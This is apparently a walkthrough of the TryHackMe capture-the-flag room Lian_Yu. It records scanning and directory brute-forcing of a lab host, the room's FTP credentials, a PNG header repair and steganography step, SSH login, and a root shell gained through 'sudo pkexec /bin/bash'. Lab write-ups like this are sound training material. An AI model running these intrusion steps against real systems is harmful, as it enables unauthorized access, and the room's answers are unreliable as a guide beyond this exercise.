# Lian-Yu-Tryhackme🧑‍💻

# 📌 Target Information
| Field        | Value            | 
|--------------|----------------------|
|Room          |  Lian_Yu  | 
|Platform     | TryHackMe        |

---
## 🧭 1. Nmap Scanning

Nmap Scan:

Command
```bash
nmap -sC -sV 10.48.129.176
```
✅ Result

<img width="1906" height="716" alt="Screenshot 2026-04-18 231721" src="https://github.com/user-attachments/assets/376e8e06-5a74-473e-a94a-b8e89bace289" />

---
## 🔍 2. Web Enumeration

Command
```bash
http://10.48.129.176
```
✅ Result

<img width="1915" height="902" alt="Screenshot 2026-04-18 231629" src="https://github.com/user-attachments/assets/8bc33e23-cc3b-49a0-aa1d-b627f4297e49" />

<img width="1908" height="834" alt="Screenshot 2026-04-18 231741" src="https://github.com/user-attachments/assets/fa8e806c-7a06-4b53-816a-ac66686af80f" />

---
Command:
```bash
gobuster dir -u http://10.48.129.176 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```
✅ Result

<img width="1919" height="571" alt="Screenshot 2026-04-18 231807" src="https://github.com/user-attachments/assets/0852dce4-065e-494f-9c23-461d219d2704" />

---
Browse:

Command
```bash
http://10.48.129.176/island
```
✅ Result

<img width="1911" height="995" alt="Screenshot 2026-04-18 231603" src="https://github.com/user-attachments/assets/78b6f77f-ef8a-41e9-b922-23a03ed11ff6" />

---
Command:
```bash
gobuster dir -u http://10.48.129.176/island -w/usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt
```
✅ Result

<img width="1892" height="575" alt="Screenshot 2026-04-18 232031" src="https://github.com/user-attachments/assets/730b318b-9e48-4372-94ef-ba49ea654b46" />

---
Browse:

Command
```bash
http://10.48.129.176/island/2100
```
✅ Result
<img width="1899" height="812" alt="Screenshot 2026-04-18 232125" src="https://github.com/user-attachments/assets/2cd24d44-0e88-488d-b144-1bc6d88f3358" />

---
Command:
```bash
gobuster dir --url 10.48.129.176/island/2100 --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x .ticket 
```
<img width="1917" height="594" alt="Screenshot 2026-04-18 232656" src="https://github.com/user-attachments/assets/224fe062-752c-4061-96f8-ebbe0e0239bc" />

---
Browse:

Command
```bash
 http://10.48.129.176/island/2100/green_arrow.ticket.
```
<img width="1917" height="601" alt="Screenshot 2026-04-18 232805" src="https://github.com/user-attachments/assets/79077504-cec7-4304-a8cc-61204bb6bd76" />

---
Decode:

<img width="1002" height="429" alt="Screenshot 2026-04-18 233907" src="https://github.com/user-attachments/assets/ae036d11-9fdc-404d-ab3f-94a56ecf277b" />

---

## 🔐 3. FTP Login
```bash
Now as we have the username and passowrd ---
Username - vigilante
password - !#th3h00d

We can log in to the FTP service

Notes: New IP Address because enter a new attack box
```

<img width="1897" height="705" alt="Screenshot 2026-04-22 234122" src="https://github.com/user-attachments/assets/b12b8c90-f9e5-4d6e-8af0-6a94bf1d5463" />

---
Download the files into the system:

<img width="1919" height="809" alt="Screenshot 2026-04-22 234154" src="https://github.com/user-attachments/assets/bef6e1c2-2104-46e2-8dac-457c7d6bb98f" />

---
Fix Corrupted PNG:
```bash
file Leave_me_alone.png
```
---
Fix header using hex editor:
```bash
hexedit Leave_me_alone.png
```
---
Replace header with PNG magic bytes:
```bash
89 50 4E 47
```
<img width="1919" height="764" alt="Screenshot 2026-04-22 235224" src="https://github.com/user-attachments/assets/0dca5c34-1eb6-4ba3-9ab8-15aa7e9a03f8" />

---
Steganography
Extract hidden file:
<img width="679" height="198" alt="image" src="https://github.com/user-attachments/assets/d2b03456-286f-4e80-9bb6-c8ca9a5f835a" />

Check Password:
<img width="403" height="28" alt="image" src="https://github.com/user-attachments/assets/bd528083-b07e-4dd0-ba5e-aff5928007b1" />

---
## 💥🔓 5. SSH Access
Login:
```bash
ssh slade@10.49.153.205
```
<img width="1919" height="782" alt="Screenshot 2026-04-23 000609" src="https://github.com/user-attachments/assets/ef184a47-6182-462b-90e7-c71300ae60ba" />

User Flag:
<img width="1858" height="194" alt="Screenshot 2026-04-23 000716" src="https://github.com/user-attachments/assets/be24680d-92e4-483c-a829-3162c2a37cfd" />

---

## 🚀 5. Privilege Escalation

Check Sudo permissions:
```bash
sudo -l
```
Ouput Shows:
```bash
pkexec
```
Exploit:
```bash
sudo pkexec /bin/bash
```
Root Flag:
```bash
cd /root
ls
cat root.txt
```
✅ Result
<img width="1885" height="756" alt="Screenshot 2026-04-23 000833" src="https://github.com/user-attachments/assets/cba5afb4-b0d8-4239-af9f-0cf1852f8c8d" />









